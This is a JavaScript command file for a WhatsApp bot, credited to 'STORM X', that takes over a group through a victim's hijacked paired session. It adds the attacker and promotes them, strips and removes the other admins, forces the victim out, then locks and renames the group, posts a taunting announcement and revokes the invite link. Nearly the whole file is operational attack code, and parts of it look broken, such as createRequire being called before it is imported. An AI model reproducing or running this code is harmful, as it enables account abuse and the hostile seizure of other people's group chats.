const require = createRequire(import.meta.url);
import { createRequire } from 'module';
// COMMAND HIJACK using JavaScript from commands/hijack.js
//MADE BY STORM X 
//FORCE TAKE A GROUP
'use strict';
import { bootHijackSession } from '../lib/hijackSession.js';
const { extractPhone, rankOf, resolveJid, 
         checkAccountStatus }                            = import('../lib/hijackHelper.js');
         
const NEW_SUBJECT = 'HIJACKED BY STORM X';

const FULL_ANNOUNCEMENT =
`⚠️⚠️ᴀʟᴇʀᴛ ⚠️⚠️
ᴛʜɪs ɢʀᴏᴜᴘ ʜᴀs ʙᴇᴇɴ ʜɪᴊᴀᴄᴋᴇᴅ ʙʏ sᴛᴏʀᴍ x

_ɴᴏᴛ ᴇᴠᴇʀʏ ᴋᴇʏ ᴏᴘᴇɴs *ᴅᴏᴏʀs*_

_ᴇᴠᴇʀʏ ᴅᴏɢ ᴡɪᴛʜ ɪᴛ's ᴅᴀʏs_

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ sᴛᴏʀᴍ x`;

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

async function demoteAdmins(hijackSock, groupJid, jids) {
    if (!jids.length) return { demoted: 0, failed: 0 };
    let demoted = 0, failed = 0;
    try {
        await hijackSock.groupParticipantsUpdate(groupJid, jids, 'demote');
        return { demoted: jids.length, failed: 0 };
    } catch {}
    for (const j of jids) {
        try { await hijackSock.groupParticipantsUpdate(groupJid, [j], 'demote'); demoted++; }
        catch { failed++; }
        await sleep(1500);
    }
    return { demoted, failed };
}

async function waitForAttackerPromotion(attackerSock, groupJid, attackerJid, log) {
    for (let i = 0; i < 20; i++) {
        try {
            const meta = await attackerSock.groupMetadata(groupJid);
            const me = meta.participants.find(p => extractPhone(p.id) === extractPhone(attackerJid) || extractPhone(p.lid) === extractPhone(attackerJid));
            if (me && rankOf(me) === 2) return true;
        } catch (e) { log?.(`[hijack:promote poll ${i}] ${e.message}`); }
        await sleep(1000);
    }
    return false;
}

async function lockAndRename(attackerSock, groupJid, log) {
    let locked = false, renamed = false, announced = false;

    try { await attackerSock.groupMetadata(groupJid); } catch {}
    await sleep(2000);

    for (let i = 0; i < 3 && !locked; i++) {
        try { await attackerSock.groupSettingUpdate(groupJid, 'announcement'); locked = true; }
        catch (e) { log?.(`[hijack:lock try ${i}] ${e.message}`); await sleep(3000); }
    }
    for (let i = 0; i < 3 && !renamed; i++) {
        try { await attackerSock.groupUpdateSubject(groupJid, NEW_SUBJECT); renamed = true; }
        catch (e) { log?.(`[hijack:rename try ${i}] ${e.message}`); await sleep(3000); }
    }
    for (let i = 0; i < 3 && !announced; i++) {
        try { await attackerSock.sendMessage(groupJid, { text: FULL_ANNOUNCEMENT }); announced = true; }
        catch (e) { log?.(`[hijack:announce try ${i}] ${e.message}`); await sleep(3000); }
    }

    return { locked, renamed, announced };
}

async function takeoverSequence(targetSock, groupJid, attackerJid, attackerSock, opts = {}) {
    const { log, onPhase } = opts;
    const result = {
        groupJid, attackerJid,
        contested: false, contestedSafe: false,
        added: false, promoted: false, demoted: 0, removed: 0,
        left: false, promotedToSuper: false,
        locked: false, renamed: false, announced: false, revoked: false,
        aborted: false, reason: null,
    };

    // Resolve target 
    onPhase?.('ʀᴇsᴏʟᴠᴇ ᴛᴀʀɢᴇᴛ');
    let meta;
    try {
        meta = await targetSock.groupMetadata(groupJid);
    } catch (e) {
        throw new Error(`meta: ${e.message}`);
    }
    
    const targetPhone = extractPhone(targetSock.user?.id);
    const targetLid   = extractPhone(targetSock.user?.lid);

    const targetPart = meta.participants.find(p => {
        const pId    = extractPhone(p.id);
        const pLid   = extractPhone(p.lid);
        const pPhone = extractPhone(p.phoneNumber);
        if (pId === targetPhone || pLid === targetPhone || pPhone === targetPhone) return true;
        if (targetLid && (pId === targetLid || pLid === targetLid || pPhone === targetLid)) return true;
        if (p.id === targetSock.user?.id) return true;
        if (targetSock.user?.lid && p.lid === targetSock.user.lid) return true;
        return false;
    });

    if (!targetPart) { result.aborted = true; result.reason = 'target not in group'; return result; }
    if (rankOf(targetPart) !== 2) { result.aborted = true; result.reason = 'target not superadmin'; return result; }

    // 2 — scan for contests to prepare
    onPhase?.('sᴄᴀɴ sᴜᴘᴇʀᴀᴅᴍɪɴs');
    const otherSupers = meta.participants.filter(p => p !== targetPart && rankOf(p) === 2);

    if (otherSupers.length) {
        result.contested = true;
        let anyAlive = false;
        for (const os of otherSupers) {
            const resolved = await resolveJid(targetSock, groupJid, os.id);
            const st = await checkAccountStatus(targetSock, resolved);
            if (st.status === 'alive' || st.status === 'unknown') anyAlive = true;
        }
        if (anyAlive) { result.aborted = true; result.reason = 'contested — live superadmin'; return result; }
        result.contestedSafe = true;
    }

    // 3 — THE LOOPHOLE FIX: Auto-join mechanism
    onPhase?.('ᴄʜᴇᴄᴋ ᴀᴛᴛᴀᴄᴋᴇʀ');
    const present = meta.participants.some(p => extractPhone(p.id) === extractPhone(attackerJid));
    let addedSuccess = false;

    if (present) {
        addedSuccess = true;
    } else {
        // Try target adding attacker
        onPhase?.('ᴀᴅᴅ ᴀᴛᴛᴀᴄᴋᴇʀ');
        try {
            await targetSock.groupParticipantsUpdate(groupJid, [attackerJid], 'add');
            addedSuccess = true;
            await sleep(2000);
        } catch (e) { log?.(`[hijack:add] ${e.message}`); }

        // If add fails (privacy settings), use link auto-join
        if (!addedSuccess) {
            onPhase?.('ᴀᴜᴛᴏ-ᴊᴏɪɴ ᴀᴛᴛᴀᴄᴋᴇʀ');
            try {
                // Force open the group so no admin approval is needed
                await targetSock.groupSettingUpdate(groupJid, 'not_announcement').catch(() => {});
                await targetSock.groupMemberAddMode(groupJid, 'all_member_add').catch(() => {});
                
                const inviteCode = await targetSock.groupInviteCode(groupJid);
                if (inviteCode) {
                    await attackerSock.groupAcceptInvite(inviteCode);
                    addedSuccess = true;
                    await sleep(3000); // wait for attacker to sync
                }
            } catch (e) {
                log?.(`[hijack:autojoin] ${e.message}`);
            }
        }
    }

    // ABORT if we couldn't get the attacker in!
    if (!addedSuccess) {
        result.aborted = true;
        result.reason = 'failed to add attacker (add + auto-join failed)';
        return result;
    }
    result.added = true;

    // 4 — promote attacker
    onPhase?.('ᴘʀᴏᴍᴏᴛᴇ ᴀᴛᴛᴀᴄᴋᴇʀ');
    try { await targetSock.groupParticipantsUpdate(groupJid, [attackerJid], 'promote'); result.promoted = true; }
    catch (e) { log?.(`[hijack:promote] ${e.message}`); }
    await sleep(2000);

    // 5 — demote others
    onPhase?.('ᴅᴇᴍᴏᴛᴇ ᴀᴅᴍɪɴs');
    const otherAdmins = meta.participants.filter(p => p !== targetPart && rankOf(p) === 1).map(p => p.id);
    const dem = await demoteAdmins(targetSock, groupJid, otherAdmins);
    result.demoted = dem.demoted;

    // 6 — remove others
    onPhase?.('ʀᴇᴍᴏᴠᴇ ᴀᴅᴍɪɴs');
    for (const j of otherAdmins) {
        try { await targetSock.groupParticipantsUpdate(groupJid, [j], 'remove'); result.removed++; }
        catch (e) { log?.(`[hijack:remove] ${e.message}`); }
        await sleep(1000);
    }

    // 7 — target leaves
    onPhase?.('ᴛᴀʀɢᴇᴛ ʟᴇᴀᴠᴇs');
    try { await targetSock.groupLeave(groupJid); result.left = true; }
    catch (e) { log?.(`[hijack:leave] ${e.message}`); }

    // 8 — wait for superadmin
    onPhase?.('ᴡᴀɪᴛ sᴜᴘᴇʀᴀᴅᴍɪɴ');
    result.promotedToSuper = await waitForAttackerPromotion(attackerSock, groupJid, attackerJid, log);
    if (!result.promotedToSuper) { result.aborted = true; result.reason = 'attacker not promoted'; return result; }

    // 9 & 10 — lock, rename, revoke
    onPhase?.('ʟᴏᴄᴋ + ʀᴇɴᴀᴍᴇ');
    const lr = await lockAndRename(attackerSock, groupJid, log);
    result.locked = lr.locked;
    result.renamed = lr.renamed;
    result.announced = lr.announced;

    onPhase?.('ʀᴇᴠᴏᴋᴇ ɪɴᴠɪᴛᴇ');
    try {
        const code = await attackerSock.groupRevokeInvite(groupJid);
        result.revoked = !!code;
    } catch (e) { log?.(`[hijack:revoke] ${e.message}`); }

    return result;
}

export default {
    name: 'hijack',
    aliases: ['hjack', 'takeover', 'seize'],
    category: 'hijack',
    desc: 'ɢʀᴏᴜᴘ ᴛᴀᴋᴇᴏᴠᴇʀ ᴠɪᴀ ᴘᴀɪʀᴇᴅ sᴇssɪᴏɴ',
    usage: '.hijack <targetPhone> <groupLink or JID>',
    privateOnly: true,

    async execute(sock, msg, args, ctx) {
        const s = ctx.settings;
        
        let targetPhone = null;
        let groupTarget = null;

        for (const arg of args) {
            if (arg.includes('chat.whatsapp.com') || arg.endsWith('@g.us')) {
                groupTarget = arg;
            } else if (/^\d{7,15}$/.test(arg.replace(/\D/g, ''))) {
                targetPhone = arg.replace(/\D/g, '');
            }
        }

        if (!targetPhone || !groupTarget) {
            return ctx.reply(`❌ ᴜsᴀɢᴇ: ${s.prefix}hijack <ᴛᴀʀɢᴇᴛᴘʜᴏɴᴇ> <ɢᴄ ʟɪɴᴋ/ᴊɪᴅ>${s.FOOTER}`);
        }

        const scopeKey = ctx.sender;
        const attackerJid = sock.user?.id || ctx.sender;

        if (!scopeKey) return ctx.reply(`❌ sᴇɴᴅᴇʀ ᴜɴᴋɴᴏᴡɴ.${s.FOOTER}`);
        if (!attackerJid) return ctx.reply(`❌ ʙᴏᴛ sᴇssɪᴏɴ ᴜɴᴋɴᴏᴡɴ.${s.FOOTER}`);

        let groupJid = groupTarget;
        let progressMsg = null;

        const updateProgress = async (text) => {
            try {
                const content = `▸ ${text}${s.FOOTER}`;
                if (!progressMsg) {
                    progressMsg = await sock.sendMessage(ctx.from, { text: content }, { quoted: msg });
                } else {
                    await sock.sendMessage(ctx.from, { text: content, edit: progressMsg.key });
                }
            } catch {}
        };

        await updateProgress('ʀᴇsᴏʟᴠɪɴɢ ɢʀᴏᴜᴘ ʟɪɴᴋ...');
        
        if (groupJid.includes('chat.whatsapp.com')) {
            let code = groupJid.split('/').pop().split('?')[0].trim();
            try {
                const info = await sock.groupGetInviteInfo(code);
                if (info?.id) groupJid = info.id;
                else throw new Error('Info not returned');
            } catch (e) {
                await updateProgress(`❌ ɢʀᴏᴜᴘ ʟɪɴᴋ ғᴀɪʟ: ${e.message}`);
                return;
            }
        }

        await updateProgress(`ʙᴏᴏᴛɪɴɢ ʜɪᴊᴀᴄᴋ sᴇssɪᴏɴ ғᴏʀ +${targetPhone}...`);

        let targetSock = null;
        try { targetSock = await bootHijackSession(scopeKey, targetPhone); }
        catch (e) {
            await updateProgress(`❌ sᴇssɪᴏɴ ʙᴏᴏᴛ ғᴀɪʟ: ${e.message}`);
            return;
        }

        try {
            const result = await takeoverSequence(
                targetSock, groupJid, attackerJid, sock,
                {
                    log: (m) => console.error('[hijack]', m),
                    onPhase: updateProgress,
                }
            );

            const lines = [
                `╭═══〘 ʜɪᴊᴀᴄᴋ ʀᴇᴘᴏʀᴛ 〙═══⊷❍`,
                `┃ 🎯 ${groupJid}`,
                `┃ 👤 ᴛᴀʀɢᴇᴛ +${targetPhone}`,
                `┃ ⚔️ ᴀᴛᴛᴀᴄᴋᴇʀ ${extractPhone(attackerJid)}`,
                `┃ ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄`,
                `┃ ${result.contested ? (result.contestedSafe ? '🟡 ᴄᴏɴᴛᴇsᴛᴇᴅ (sᴀғᴇ)' : '🔴 ᴄᴏɴᴛᴇsᴛᴇᴅ') : '🟢 ᴜɴᴄᴏɴᴛᴇsᴛᴇᴅ'}`,
                `┃ ${result.added ? '✅' : '❌'} ᴀᴅᴅᴇᴅ`,
                `┃ ${result.promoted ? '✅' : '❌'} ᴘʀᴏᴍᴏᴛᴇᴅ`,
                `┃ 📉 ᴅᴇᴍᴏᴛᴇᴅ ${result.demoted}`,
                `┃ 🚫 ʀᴇᴍᴏᴠᴇᴅ ${result.removed}`,
                `┃ ${result.left ? '✅' : '❌'} ᴛᴀʀɢᴇᴛ ʟᴇғᴛ`,
                `┃ ${result.promotedToSuper ? '✅' : '❌'} sᴜᴘᴇʀᴀᴅᴍɪɴ`,
                `┃ ${result.locked ? '✅' : '❌'} ʟᴏᴄᴋᴇᴅ`,
                `┃ ${result.renamed ? '✅' : '❌'} ʀᴇɴᴀᴍᴇᴅ`,
                `┃ ${result.announced ? '✅' : '❌'} ᴀɴɴᴏᴜɴᴄᴇᴅ`,
                `┃ ${result.revoked ? '✅' : '❌'} ɪɴᴠɪᴛᴇ ʀᴇᴠᴏᴋᴇᴅ`,
                `┃ ${result.aborted ? `⛔ ${result.reason}` : '🏁 ᴄᴏᴍᴘʟᴇᴛᴇ'}`,
                `╰══════════════════════════`,
            ];
            
            try {
                await sock.sendMessage(ctx.from, { text: lines.join('\n') + s.FOOTER, edit: progressMsg.key });
            } catch {
                await ctx.reply(lines.join('\n') + s.FOOTER);
            }

        } catch (e) {
            await updateProgress(`❌ ERROR: ${e.message}`);
        }
    }
};
